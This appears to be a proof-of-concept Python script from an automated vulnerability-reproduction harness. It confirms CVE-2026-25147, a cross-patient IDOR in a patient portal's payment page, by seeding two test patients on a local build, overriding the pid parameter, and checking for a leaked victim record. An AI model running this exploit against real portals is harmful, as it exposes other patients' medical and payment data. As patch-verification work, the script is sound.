#!/usr/bin/env python3
"""CVE-2026-25147 portal cross-patient IDOR in portal/portal_payment.php.

In a patient-portal session, pid is pinned to $_SESSION['pid']. On vuln 7.0.4.0 the page then
UNCONDITIONALLY overrides it from the request:
    $pid = $_REQUEST['pid'] ?? $pid;
    $pid = ($_REQUEST['hidden_patient_code'] ?? null) > 0 ? $_REQUEST['hidden_patient_code'] : $pid;
so a logged-in portal patient A can set ?pid=B and the payment page operates on patient B
(cross-patient access). The 8.0.0.x fix wraps both lines in `if (!$isPortal) { ... }`, so in a
portal session the override is ignored and pid stays the session patient.

Confirm (read-only; snapshot/restore of the two seeded tables): portal-login as A, request
portal_payment.php?pid=B, and read the effective pid the page adopts (hidden_patient_code) plus
whether B's distinctive name leaks. Vuln -> pid becomes B; patched -> stays A.

Tests the single target given by --target; run it once per build for the differential.
Exit codes: 0 confirmed, 2 not confirmed (or baseline unreadable), 3 environment error.

STATUS: NO LOGIC CHANGE in this correction pass; only this docstring was updated. No defect was
found in the exploit logic. results/cve/CVE-2026-25147/attempts.jsonl (2026-12-25T06:55:37Z)
logs this PoC run directly against 7.0.4.0 on :8087 with exit 0, pid 925148 adopted and the
victim name leaked. It was not re-run during this pass (execution was not approved).

LIKELY CAUSE OF "[M1] Verdict: FAIL": run_poc.py exits 2 for any unconfirmed verdict, even when
the PoC itself exits 0, so "PoC exited 2" is the runner's code and not necessarily this
script's. "confirm_pattern" in data/cve_2026_25147.json is a prose description, and run_poc.py
requires it verbatim in the output. This PoC deliberately does not echo it: a hardcoded copy
would prove nothing, and the text also asserts a patched-build result that one run cannot test.

ACTION NEEDED (outside this file): set confirm_pattern to a real marker, e.g.
"[+] CONFIRMED: CVE-2026-25147". Until then run_poc.py reports FAIL on every build, patched
included, so any recorded patched_fail=true for this CVE is not evidence of a differential.
"""
import argparse, os, re, sys, traceback
from pathlib import Path
from urllib.parse import urlparse

for _d in [p / "src" for p in Path(__file__).resolve().parents] + [Path("/home/rezwan/amender-v2/src")]:
    if (_d / "stage0_portal.py").is_file():
        sys.path.insert(0, str(_d))
        break
import db_snapshot as snap, stage0_portal as sp

# Distinct from the harness-seeded portal patients (pid 900100, 900101, ...).
A_PID, B_PID = 925147, 925148
B_LNAME = "VICTIM25147B"
TABLES = ["patient_data", "patient_access_onsite"]


def effective_pid(html):
    for tag in re.findall(r"<input\b[^>]*hidden_patient_code[^>]*>", html, re.I):
        m = re.search(r"\bvalue\s*=\s*['\"]?(\d+)", tag, re.I)
        if m:
            return int(m.group(1))
    return None


def run(port, base, pw, site):
    sp.provision_patient(port, A_PID, "amndrA25147", pw, "a25147@example.com", fname="AttackerA", lname="AMNDR25147A")
    sp.provision_patient(port, B_PID, "amndrB25147", pw, "b25147@example.com", fname="Victim", lname=B_LNAME)
    # provision_patient does not report SQL errors, so check the rows landed
    for table in TABLES:
        n = snap.row_count(port, table, f"pid IN ({A_PID},{B_PID})")
        if n != 2:
            raise RuntimeError(f"seeding {table} failed: expected 2 rows, found {n}")
    s = sp.portal_login(base, "amndrA25147", pw, "a25147@example.com", site=site)
    if not s:
        raise RuntimeError("portal sign-in as patient A did not succeed")
    url = f"{base}/portal/portal_payment.php"
    # baseline: no pid override -> should be A
    r0 = s.get(url, params={"site": site}, timeout=15, verify=False)
    # attack: override pid to B
    r1 = s.get(url, params={"site": site, "pid": str(B_PID)}, timeout=15, verify=False)
    return {"baseline_pid": effective_pid(r0.text), "attack_pid": effective_pid(r1.text),
            "baseline_has_b": B_LNAME in r0.text, "b_name_leaked": B_LNAME in r1.text,
            "http": (r0.status_code, r1.status_code)}


def main():
    ap = argparse.ArgumentParser(description="CVE-2026-25147 portal cross-patient IDOR check")
    ap.add_argument("-t", "--target", default=os.environ.get("AMENDER_TARGET", "http://127.0.0.1:8081"))
    ap.add_argument("-u", "--user", default="", help="accepted for the runner; own patients are seeded")
    ap.add_argument("-P", "--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("-f", "--file", default="", help="accepted for the runner; unused")
    ap.add_argument("--site", default="default")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    u = urlparse(base)
    port = u.port or (443 if u.scheme == "https" else 80)
    print(f"===== [{base}] =====")
    try:
        # Outside the inner try: restore() must never run without a good snapshot.
        snap.snapshot(port, TABLES)
        try:
            r = run(port, base, args.password, args.site)
        finally:
            snap.restore(port, TABLES)
            left = snap.row_count(port, "patient_data", f"pid IN ({A_PID},{B_PID})")
            print(f"  restored; residual seeded rows={left}")
    except Exception as e:
        traceback.print_exc()
        print(f"[-] INCONCLUSIVE: {type(e).__name__}: {e}")
        return 3

    print(f"  http(base/attack)={r['http']}")
    print(f"  baseline effective pid (no override): {r['baseline_pid']} (should be A={A_PID})")
    print(f"  effective pid with ?pid={B_PID}: {r['attack_pid']}")
    print(f"  victim B lname '{B_LNAME}' in response: baseline={r['baseline_has_b']} attack={r['b_name_leaked']}")
    if r["baseline_pid"] != A_PID or r["baseline_has_b"]:
        print("[-] INCONCLUSIVE: baseline request did not show patient A's own payment page")
        return 2
    if r["attack_pid"] == B_PID:
        print(f"[+] CONFIRMED: CVE-2026-25147 portal session of pid {A_PID} adopted victim pid {B_PID}")
        return 0
    print("[-] NOT CONFIRMED: the portal session did not adopt the victim pid")
    return 2


if __name__ == "__main__":
    sys.exit(main())
